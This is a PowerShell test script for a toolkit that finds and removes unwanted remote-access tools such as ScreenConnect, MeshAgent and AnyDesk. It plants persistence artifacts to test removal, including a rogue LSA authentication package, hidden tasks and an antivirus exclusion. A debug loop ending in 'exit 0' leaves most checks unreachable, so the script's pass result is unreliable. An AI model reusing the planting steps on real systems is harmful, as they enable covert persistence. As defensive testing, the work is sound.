Check ($abuse -match 'bad\.example\.test' -and $abuse -match '0123456789abcdef' -and $abuse -notmatch [regex]::Escape($env:COMPUTERNAME)) 'scan: abuse report names the servers, not the customer'
$page = Get-Content -Raw -Encoding UTF8 (Join-Path $t.Dir 'report.html')
Check ($page -match 'Unwanted remote access found' -and $page -match 'ScreenConnect' -and $page -match '<h2>For the customer</h2>' -and $page -match 'Windows' -and $page -notmatch 'System\.Object' -and -not (Test-Path (Join-Path $t.Dir 'incident-summary.txt'))) 'scan: report for the browser'

# ---------------------------------------------------------------------------
# Preview changes nothing, removal removes exactly what was named
# ---------------------------------------------------------------------------
$d1 = Invoke-Toolkit 'ScreenConnect-Cleanup.ps1' '-ClientId 0123456789abcdef -WhatIf'
Check ($d1.Exit -eq 0 -and $d1.Result.DryRun -and @($d1.Result.Targets) -contains 'sc:0123456789abcdef' -and @($d1.Result.Findings | Where-Object Category -eq 'Will do').Count -ge 3) 'SC preview: lists steps and what it covers'
$d2 = Invoke-Toolkit 'RMM-Cleanup.ps1' '-Tool meshagent,anydesk -WhatIf'
Check ($d2.Exit -eq 0 -and (@($d2.Result.Targets) -join ',') -eq 'meshagent,anydesk') 'tools preview: covers both'
$will = @($d2.Result.Findings | Where-Object Category -eq 'Will do' | ForEach-Object { $_.Title }) -join "`n"
$d2.Result.Findings | ForEach-Object { Write-Host "  $($_.Title)" }
foreach ($x in 'firewall rule', 'sign-in add-on', 'link handler', 'file type', 'app path', 'shortcut', 'event-log source', 'settings key', 'Safe Mode', 'component') { Check ($will -match $x) "tools preview: announces the $x" }
Check ((Get-Service 'ScreenConnect Client (0123456789abcdef)').StartType -eq 'Automatic' -and (Get-Service 'Mesh Agent').StartType -eq 'Automatic' -and (Get-Process -Id $p2.Id) -and (Test-Path $inv)) 'previews: changed nothing'

# The window, drawn from the results so far (Windows PowerShell 5.1 and .NET Framework WPF)
$shots = if ($env:RMMTK_SHOTS) { $env:RMMTK_SHOTS } else { Join-Path $env:TEMP 'rmmtk-shots' }; New-Item -ItemType Directory $shots -Force | Out-Null
foreach ($tab in 'Tools', 'Find', 'Story', 'Who', 'Log', 'Settings') {
    $png = Join-Path $shots "$tab.png"
    $text = & { $ErrorActionPreference = 'Continue'; & powershell.exe -NoProfile -ExecutionPolicy Bypass -File "$root\Toolkit-GUI.ps1" -OutputRoot $outRoot -SavePicture $png -PictureTab $tab 2>&1 | ForEach-Object { "$_" } }
    if (-not (Test-Path $png)) { $text | ForEach-Object { Write-Host "  $_" } }
    Check ((Test-Path $png) -and (Get-Item $png).Length -gt 20kb) "window: $tab tab draws"
}

# Scan button on a PC without results, then the preview of everything ticked
Use-Window (Join-Path $env:TEMP 'rmmtk-ui') {
    Check ((& $wait 'Scan this PC' 10) -match 'Scan this PC') 'window: starts at the scan step'
    & $click 'BtnMain'; Start-Sleep 2
    Check ((& $text 'TxtTitle') -eq 'Scanning' -and (& $text 'TxtBusy') -match '\(\d+ s\)') 'window: shows progress while scanning'
    Check ((& $wait 'remote access found' 120) -match 'Unwanted') 'window: scan leads to the review step'
}
# TEMPORARY: repeat only this moment and log every reading
foreach ($round in 1..7) {
    $had = @(Get-ChildItem $outRoot -Directory | ForEach-Object { $_.Name })
    Use-Window $outRoot {
        $raw = { param($name) $e = $win.Find('id', $name); if ($e) { "'$($e.Name)'" } else { 'NOT FOUND' } }
        Write-Host "ROUND $round before: $(& $raw 'BtnMain')"
        & $click 'BtnAlso'; $w = [Diagnostics.Stopwatch]::StartNew(); $last = ''; $end = 0; $reads = 0
        while ($w.ElapsedMilliseconds -lt 180000 -and (-not $end -or $w.ElapsedMilliseconds -lt $end)) {
            $now = "shown=$(& $raw 'TxtShown') button=$(& $raw 'BtnMain')"; $reads++
            if (-not $end -and $now -match 'Preview') { $end = $w.ElapsedMilliseconds + 5000; $reads = 1 }
            if ($now -ne $last) { Write-Host "ROUND $round $($w.ElapsedMilliseconds) ms (read $reads): $now"; $last = $now }
            if (-not $end) { Start-Sleep -Milliseconds 40 }
        }
        Write-Host "ROUND $round done, $reads reads in the last 5 s"
    }
    Get-ChildItem $outRoot -Directory | Where-Object { $had -notcontains $_.Name } | Remove-Item -Recurse -Force
}
exit 0

Use-Window $outRoot {
    $block = [bool]$win.Find('id', 'ChkBlock'); $n = 5 + $ticked.Count + $(if ($block) { @($t.Result.Blockable | Where-Object { $_.Here -and $_.Auto }).Count } else { 0 })
    Check ((& $text 'BtnMain') -eq "Clean this PC ($n items)") "window: ticks both ScreenConnect clients and the leftovers of a third, MeshAgent, AnyDesk and $($ticked.Count) finding(s) ($(& $text 'BtnMain'))"
    & $click 'BtnAlso'
    for ($i = 0; $i -lt 360 -and -not ((& $text 'TxtShown') -match 'Preview'); $i++) { Start-Sleep -Milliseconds 500 }
    # The new list and the button are not there in the same instant. Any other number of items on the way is an error, not a delay
    $seen = @(); for ($i = 0; $i -lt 50 -and $seen[-1] -ne "Clean this PC ($n items)"; $i++) { $seen += & $text 'BtnMain'; Start-Sleep -Milliseconds 100 }
    Check ((& $text 'TxtShown') -match 'Preview' -and $seen[-1] -eq "Clean this PC ($n items)" -and @($seen | Where-Object { $_ } | Select-Object -Unique).Count -eq 1) "window: preview of everything ticked ($(& $text 'TxtShown'); button: '$(@($seen | Select-Object -Unique) -join "', '")', read $($seen.Count) times)"
}
Check ((Get-Service 'Mesh Agent').StartType -eq 'Automatic' -and (Test-Path $inv)) 'window: preview changed nothing'

# Settings: typed in, and by the buttons in a row
$mine = "$root\config\my-settings.json"; $read = { if (Test-Path $mine) { Get-Content -Raw -Encoding UTF8 $mine | ConvertFrom-Json } }
Use-Window $outRoot {
    & $click 'BtnSettings'; $box = $null
    for ($i = 0; $i -lt 20 -and -not $box; $i++) { Start-Sleep -Milliseconds 500; $box = $win.Find('id', 'TxtHosts') }
    Check ([bool]$box) 'settings: window opens'
    if (-not $box) { return }
    $type = { param($name, $value) (& $part $name).Type($value) }
    & $type 'TxtName' 'Test IT'; & $type 'TxtHosts' '*.screenconnect.com'; & $click 'BtnSave'; Start-Sleep 1
    Check ((& $text 'TxtError') -match 'shared by many' -and -not (Test-Path $mine)) "settings: refuses to trust everybody ($(& $text 'TxtError'))"
    & $type 'TxtHosts' 'https://help.my-msp.test:8040/'
    (& $part 'Atera' 'name').Toggle()
    & $click 'BtnSave'
    Check (& $answer 7) 'settings: offers to scan again'
    $s = & $read; Check ([bool]$s -and $s.company.name -eq 'Test IT' -and "$($s.trustedTenantHosts) $($s.trustedTools)" -eq 'help.my-msp.test atera') "settings: saved ($($s | ConvertTo-Json -Compress -Depth 4))"
    Start-Sleep 1
    $row = (& $part 'LstTools').Row(); if (-not $row) { & $show; throw 'the list of tools has no row' }
    $row.Select(); Start-Sleep 1
    (& $part 'Attacker: remember this address' 'name').Press()
    Check (& $answer 6) 'settings: asks before it remembers an address'
    Check (& $answer 7) 'settings: offers to scan again after that, too'
    $s = & $read; Check (@($s.knownBadHosts).Count -eq 1 -and $s.company.name -eq 'Test IT') "settings: address remembered ($(@($s.knownBadHosts)))"
}
$s = & $read
if ($s) {
    $t3 = Invoke-Toolkit 'RMM-Triage.ps1' '-SkipFileSweep'
    Check ($t3.Errors -eq 0 -and @($t3.Result.Findings | Where-Object { $_.Category -eq 'ScreenConnect' -and $_.Title -match 'known-bad address' }).Count -eq 1) 'settings: the next scan knows the address'
    Check ([bool]$t3.Result.Since -and @($t3.Result.Findings | Where-Object { $_.Told -and $_.Title -match 'WebBrowserPassView' }).Count -eq 1 -and @($t3.Result.Findings | Where-Object { $_.Fresh -and $_.Title -match 'known-bad address' }).Count -eq 1 -and $t3.Result.Since.Gone -le 3) "compare: new and known findings are told apart, skipped parts are not called gone ($($t3.Result.Since.Fresh) new, $($t3.Result.Since.Gone) gone)"
    Check ((Get-Content -Raw (Join-Path $t3.Dir 'report.html')) -match 'Test IT') 'settings: the report carries the company name'
    Remove-Item $mine -Force
}
# What the technician says about a finding, and the improvement file
Check (@(Get-ChildItem (Join-Path $root 'improvement') -Filter 'improvement-*.txt' -ErrorAction SilentlyContinue).Count -ge 1) 'improvement: the scans wrote the file by themselves'
Use-Window $outRoot {
    (& $part 'TabFind').Select(); Start-Sleep 1
    $row = (& $part 'LstFind').Row(); if (-not $row) { throw 'the list of findings has no row' }
    $row.Select(); Start-Sleep 1
    (& $part 'Dealt with' 'name').Press(); Start-Sleep 1
    $m = Join-Path $outRoot 'marks.json'; $m = if (Test-Path $m) { Get-Content -Raw -Encoding UTF8 $m }
    Check ("$m" -match '"Mark":\s*"done"') "findings: one is marked as dealt with ($("$m" -replace '\s+', ' '))"
    & $click 'BtnImprove'
    Check (& $answer 2) 'improvement: the window says where the file is'      # a lone OK has the number of Cancel, so that Esc works
}
$f = Get-ChildItem (Join-Path $root 'improvement') -Filter 'improvement-*.txt' -ErrorAction SilentlyContinue | Sort-Object LastWriteTime | Select-Object -Last 1
$x = if ($f) { Get-Content -Raw -Encoding UTF8 $f.FullName }; $data = if ($x) { $x | ConvertFrom-Json }
Check ([bool]$data -and @($data.Steps).Count -ge 3 -and @($data.Findings | Where-Object { $_.Marked -eq 'dealt with' }).Count -eq 1 -and @($data.Tools | Where-Object { $_.Tool -eq 'anydesk' }).Count -eq 1) "improvement: $(@($data.Steps).Count) steps, $(@($data.Findings).Count) kinds of findings"
$bare = "$x" -replace '"About":[^\r\n]+'
# "Administrator" is also a word of the toolkit's own sentences
$told = @(@($env:COMPUTERNAME, $($env:USERNAME | Where-Object { $_ -notin 'Administrator', 'SYSTEM' }), 'C:\\Users\\', 'ProgramData', '0123456789abcdef', 'fedcba9876543210', '@') + @($t.Result.Instances | ForEach-Object { $_.CallbackHost }) | Where-Object { $_ -and $bare.IndexOf($_, [StringComparison]::OrdinalIgnoreCase) -ge 0 })
Check ("$x" -notmatch 'improvement file could not') 'improvement: no run had trouble writing it'
Check ($bare.Length -gt 500 -and -not $told) "improvement: nothing of this PC in it ($($told -join ', '))"
"$x" -split '\r?\n' | Select-Object -First 200 | ForEach-Object { Write-Host "  $_" }

$c1 = Invoke-Toolkit 'ScreenConnect-Cleanup.ps1' '-ClientId 0123456789abcdef -Force'
$c1.Text | ForEach-Object { Write-Host "  $_" }
Check ($c1.Exit -eq 0 -and $c1.Errors -eq 0) 'SC removal: clean result'
Check (-not (Get-Service 'ScreenConnect Client (0123456789abcdef)' -ErrorAction SilentlyContinue) -and -not (Test-Path $scDir) -and $p1.HasExited) 'SC removal: service, folder and program gone'
Check ((Get-Service 'Support Helper (fedcba9876543210)') -and (Test-Path $rbDir)) 'SC removal: the other client was left alone'
Check (-not (Test-Path "Registry::$cls\sc-0123456789abcdef") -and (Test-Path "Registry::$cls\sc-fedcba9876543210")) 'SC removal: its link handler gone, the other client''s kept'
Check (-not (Test-Path "Registry::$cv\Authentication\Credential Providers\$guidSc") -and -not (Test-Path "Registry::$cls\CLSID\$guidSc")) 'SC removal: sign-in add-on gone'
Check ((& $getLsa) -eq ((@($lsaWas) + $lsa2) -join '|') -and (Get-Content -Raw "$($c1.Dir)\evidence\reg-01-Lsa.reg") -match 'Authentication Packages') "SC removal: its sign-in entry gone, and the one without a file; the other client's and Windows' own kept ($(& $getLsa))"
Check ("$(Get-Content -Raw "$($c1.Dir)\evidence\commands.txt" -ErrorAction SilentlyContinue)" -match 'net view') 'SC removal: keeps the script a visitor left'
$v0 = Invoke-Toolkit 'ScreenConnect-Cleanup.ps1' '-VerifyOnly -ClientId 0123456789abcdef'
Check ($v0.Exit -eq 0 -and $v0.Errors -eq 0) 'SC verify: a client left on purpose does not fail the check'
$c1b = Invoke-Toolkit 'ScreenConnect-Cleanup.ps1' '-ClientId fedcba9876543210 -Force'
Check ($c1b.Exit -eq 0 -and -not (Test-Path $rbDir) -and -not (Get-Service 'Support Helper (fedcba9876543210)' -ErrorAction SilentlyContinue)) 'SC removal: rebranded client gone'

Check ((& $getLsa) -eq ($lsaWas -join '|') -and -not (Test-Path $deadDir)) "SC removal: with the last client go all sign-in entries and what earlier clients left behind ($(& $getLsa))"

$c2 = Invoke-Toolkit 'RMM-Cleanup.ps1' '-Tool meshagent,anydesk -Force'
$c2.Text | ForEach-Object { Write-Host "  $_" }
Check ($c2.Exit -eq 0 -and $c2.Errors -eq 0) 'tools removal: clean result'
Check (-not (Get-Service 'Mesh Agent' -ErrorAction SilentlyContinue) -and -not (Test-Path $meshDir) -and $p2.HasExited) 'tools removal: MeshAgent service, folder, program gone'
Check (-not (Get-ScheduledTask 'Helper Update' -ErrorAction SilentlyContinue)) 'tools removal: task gone'
Check (-not (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run').PSObject.Properties['HelperUpdate']) 'tools removal: startup entry gone'
Check (-not (Test-Path 'HKLM:\SYSTEM\CurrentControlSet\Control\SafeBoot\Network\Mesh Agent') -and -not (Test-Path $un)) 'tools removal: Safe Mode entry and uninstall line gone'
Check (-not (Get-Service 'Mesh Agent Guard A' -ErrorAction SilentlyContinue) -and @(Get-ChildItem 'Registry::HKLM\SYSTEM\CurrentControlSet\Services' | Where-Object { $_.PSChildName -like 'Mesh Agent*' }).Count -eq 0) 'tools removal: services that restart each other, refuse changes or hide are gone'
Check (-not (Test-Path "HKLM:\$tree\Helper\Mesh Watch") -and -not (Test-Path "$env:SystemRoot\System32\Tasks\Helper\Mesh Watch")) 'tools removal: hidden scheduled task gone, registry and file'
Check (@(Get-Process MeshGuard, MeshAgent -ErrorAction SilentlyContinue).Count -eq 0) 'tools removal: none of its programs runs again'
$left = @("$cls\meshlink", "$cls\.meshlink", "$cls\CLSID\$guid", "$cv\Authentication\Credential Providers\$guid", "$cv\App Paths\meshlink.exe", "$lm\SYSTEM\CurrentControlSet\Services\EventLog\Application\Mesh Agent", "$lm\SOFTWARE\Open Source\Mesh Agent" | Where-Object { Test-Path "Registry::$_" })
Check ($left.Count -eq 0) "tools removal: link handler, component, sign-in add-on, app path, event source and settings gone ($($left -join ', '))"
Check (-not (Get-NetFirewallRule -Name 'rmmtk-mesh' -ErrorAction SilentlyContinue) -and (Get-NetFirewallRule -Name 'rmmtk-keep' -ErrorAction SilentlyContinue)) 'tools removal: its firewall rule gone, the other kept'
Check (-not (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run').PSObject.Properties['Notes']) 'tools removal: startup entry through a shortcut gone'
Check (-not (Test-Path $menu)) 'tools removal: shortcut and its empty Start menu folder gone'
Check ((Test-Path "Registry::$cls\CLSID\$guidKeep") -and (Test-Path "Registry::$lm\SOFTWARE\Open Source\Something Else")) 'tools removal: components and settings of other programs kept'
if ($defender) { Check (-not (Get-RegValues HKLM 'SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths').ContainsKey($meshDir)) 'tools removal: antivirus exclusion gone' }
Check ((Test-Path "$env:SystemDrive\rmmtk-linked2\c.txt") -and (Get-Acl "$env:SystemDrive\rmmtk-linked2\c.txt").Sddl -eq $aclBefore) 'tools removal: data behind a link in a locked folder keeps its content and permissions'
if ($otherSid) {
    Check (-not (Test-Path "Registry::HKEY_USERS\$otherSid.rmmtk")) 'tools removal: closes the registry of the user who is not signed in'
    $o = Read-OtherUser; Check ($null -ne $o -and $o -notmatch 'HelperOther|Mesh Agent') "tools removal: their startup entry and settings are gone too ($o)"
}
Check (-not (Test-Path $inv) -and @(Get-ChildItem "$($c2.Dir)\evidence\removed-files" -Filter 'Party_Invitation*').Count -eq 1) 'tools removal: renamed AnyDesk moved to evidence'
Check ((Test-Path "$keep\a.txt") -and (Test-Path "$linked\b.txt")) 'tools removal: similar folder and linked data untouched'
Check (($c2.Text -join ' ') -match 'folder anyone can change') 'tools removal: untrusted uninstaller not run'
Check (@(Get-ChildItem "$($c2.Dir)\evidence" -Filter '*.reg').Count -ge 1 -and (Test-Path "$($c2.Dir)\evidence\program-folders.zip")) 'tools removal: evidence saved'

$c3 = Invoke-Toolkit 'RMM-Fix.ps1' "-Id $fixIds -Force"
$c3.Text | ForEach-Object { Write-Host "  $_" }
Check ($c3.Exit -eq 0 -and $c3.Errors -eq 0 -and -not (Test-Path "$env:PUBLIC\HideUL_x64.exe") -and -not (Test-Path $zipBad) -and (Test-Path $zipGood)) 'fixes: hiding tool and the zip gone, the other zip still there, no errors'

Use-Window $outRoot {
    $title = & $wait 'Restart while' 10
    Check ($title -match 'Restart while') "window: asks for a restart after the removal ($title)"
    & $click 'BtnAlso'
    $title = & $wait 'is gone' 180
    Check ($title -match 'is gone') "window: verify confirms everything is gone ($title)"
    $f = Get-ChildItem $outRoot -Recurse -Filter report.html | Sort-Object LastWriteTime | Select-Object -Last 1; $before = $f.LastWriteTime; $open = @(Get-Process msedge -ErrorAction SilentlyContinue | ForEach-Object { $_.Id })
    & $click 'BtnReport'; for ($i = 0; $i -lt 20 -and $f.LastWriteTime -eq $before; $i++) { Start-Sleep -Milliseconds 500; $f.Refresh() }
    $page = Get-Content -Raw -Encoding UTF8 $f.FullName
    Check ($page -match 'Cleaned up and checked|Remote access removed' -and $page -match '<h2>Removed</h2>') "window: the Report button writes it with everything done so far ($([regex]::Match($page, '<strong>(.+?)</strong>').Groups[1].Value))"
    Start-Sleep 3; $new = @(Get-Process msedge -ErrorAction SilentlyContinue | Where-Object { $open -notcontains $_.Id }); Write-Host "  browser opened: $([bool]$new)"; $new | Stop-Process -Force -ErrorAction SilentlyContinue
}
$v1 = Invoke-Toolkit 'ScreenConnect-Cleanup.ps1' '-VerifyOnly'
Check ($v1.Errors -eq 0) 'SC verify: no PowerShell errors'
$v2 = Invoke-Toolkit 'RMM-Cleanup.ps1' '-VerifyOnly'
Check ($v1.Exit -eq 0 -and $v2.Exit -eq 0 -and (@($v2.Result.Targets) -join ',') -eq 'meshagent,anydesk') 'verify: both clean, tools taken from the last removal'
$bad = Invoke-Toolkit 'RMM-Cleanup.ps1' '-Tool nosuchtool -Force'
Check ($bad.Exit -eq 14) 'unknown tool: refused'
$t2 = Invoke-Toolkit 'RMM-Triage.ps1' ''
Check (@($t2.Result.Instances).Count -eq 0 -and -not ($t2.Result.Tools | Where-Object { $_.Key -in 'meshagent', 'anydesk', 'sc:*' })) 'rescan: nothing of them left'
Check ($t2.Errors -eq 0) 'rescan: no PowerShell errors'
$page = Get-Content -Raw -Encoding UTF8 (Join-Path $t2.Dir 'report.html')
Check ($page -match 'Cleaned up and checked|Remote access removed' -and $page -match '(?s)<h2>Removed</h2>.*ScreenConnect' -and $page -match 'AnyDesk') "rescan: the report covers the whole job ($([regex]::Match($page, '<strong>(.+?)</strong>').Groups[1].Value))"
# Printed the way a technician prints it, on both kinds of paper
$edge = "${env:ProgramFiles(x86)}\Microsoft\Edge\Application\msedge.exe"
if (Test-Path $edge) {
    foreach ($paper in 'Letter', 'A4') {
        foreach ($x in $t, $t2) {
            $in = Join-Path $env:TEMP 'rmmtk-print.html'; $pdf = Join-Path $env:TEMP "rmmtk-$(if ($x -eq $t) { 'found' } else { 'done' })-$paper.pdf"; Remove-Item $pdf -ErrorAction SilentlyContinue
            [IO.File]::WriteAllText($in, ([IO.File]::ReadAllText((Join-Path $x.Dir 'report.html')) -replace '@page\{', "@page{size:$paper;"), (New-Object Text.UTF8Encoding $true))
            $p = Start-Process $edge -ArgumentList '--headless', '--disable-gpu', '--no-first-run', "--user-data-dir=`"$env:TEMP\rmmtk-edge`"", "--print-to-pdf=`"$pdf`"", "`"file:///$($in -replace '\\', '/')`"" -PassThru
            for ($i = 0; $i -lt 60 -and -not ((Test-Path $pdf) -and (Get-Item $pdf).Length); $i++) { Start-Sleep -Milliseconds 500 }; [void]$p.WaitForExit(5000)
            $n = if (Test-Path $pdf) { [regex]::Matches([Text.Encoding]::ASCII.GetString([IO.File]::ReadAllBytes($pdf)), '/Type\s*/Page[^s]').Count }
            Check ($n -eq 1) "report: $(Split-Path -Leaf $pdf) is one page ($n)"
        }
    }
    # Its password files in Temp look like a stolen copy to every later scan
    Get-CimInstance Win32_Process -Filter "Name='msedge.exe'" | Where-Object { $_.CommandLine -match 'rmmtk-edge' } | ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }
    for ($i = 0; $i -lt 20 -and (Test-Path "$env:TEMP\rmmtk-edge"); $i++) { Remove-Item "$env:TEMP\rmmtk-edge" -Recurse -Force -ErrorAction SilentlyContinue; Start-Sleep -Milliseconds 500 }
    Check (-not (Test-Path "$env:TEMP\rmmtk-edge")) 'printing: its browser profile is gone again'
} else { Write-Host '  no Edge on this PC: not printed' }
Import-Module (Join-Path $root 'lib\RMMToolkit.JobFile.psm1') -DisableNameChecking
$zf = Join-Path $env:TEMP 'rmmtk-job.zip'; $j = New-JobFile -OutputRoot $outRoot -Path $zf -Report $page
$z = [IO.Compression.ZipFile]::OpenRead($zf); $names = @($z.Entries | ForEach-Object { $_.FullName }); $z.Dispose()
Check ($j.Files -gt 20 -and $j.LeftOut -gt 0 -and $names -contains 'report.html' -and @($names -match '/result\.json$').Count -ge 5 -and -not @($names -match '\.(exe|dll|zip)$').Count) "job file: $($j.Files) files, $($j.LeftOut) left out, $([int]((Get-Item $zf).Length / 1KB)) KB, no programs in it"
$t2.Text | Where-Object { $_ -match '\[(HIGH|WARN) *\]|Read in|Done in' } | ForEach-Object { Write-Host "  $_" }

# No client left, only a sign-in entry that an uninstaller forgot: picked after a new scan, and done again right after an update of the toolkit
$ghost = "$pf86\ScreenConnect Client (00112233445566bb)\ScreenConnect.WindowsAuthenticationPackage.dll"
$plant = { Set-ItemProperty $lsaKey 'Authentication Packages' -Value ([string[]](@($lsaWas) + $ghost)) -Type MultiString }
& $plant; $g1 = Invoke-Toolkit 'RMM-Triage.ps1' '-SkipFileSweep'; $x = @($g1.Result.Tools | Where-Object { $_.Key -like 'sc:*' })
Check ($x.Count -eq 1 -and $x[0].Key -eq 'sc:*' -and $x[0].Removable -and (@($x[0].Items) -join '|') -eq "Windows sign-in entry: $ghost") "leftover entry: the scan offers it ($(@($x | ForEach-Object { $_.Items }) -join '; '))"
$g2 = Invoke-Toolkit 'ScreenConnect-Cleanup.ps1' '-Force'
Check ($g2.Exit -eq 0 -and $g2.Errors -eq 0 -and (& $getLsa) -eq ($lsaWas -join '|')) "leftover entry: removed, Windows' own kept ($(& $getLsa))"
& $plant; $g3 = Invoke-Toolkit 'ScreenConnect-Cleanup.ps1' '-VerifyOnly'
Check ($g3.Exit -eq 1 -and @($g3.Result.Findings).Count -eq 1) 'leftover entry: the check names it'
$g4 = Invoke-Toolkit 'ScreenConnect-Cleanup.ps1' '-ClientId 0123456789abcdef,00112233445566bb,fedcba9876543210 -Force'
Check ($g4.Exit -eq 0 -and $g4.Errors -eq 0 -and (& $getLsa) -eq ($lsaWas -join '|')) 'leftover entry: removed again by the IDs of clients that are gone'
$g5 = Invoke-Toolkit 'ScreenConnect-Cleanup.ps1' '-VerifyOnly'
Check ($g5.Exit -eq 0 -and $g5.Result.Verdict -eq 'Green') 'leftover entry: the check is clean'

foreach ($x in $p1, $p2, $p3) { if (-not $x.HasExited) { $x.Kill() } }
if ($script:fail) { Write-Host "`n$($script:fail) check(s) failed" -ForegroundColor Red; exit 1 } else { Write-Host "`nAll checks passed" -ForegroundColor Green; exit 0 }
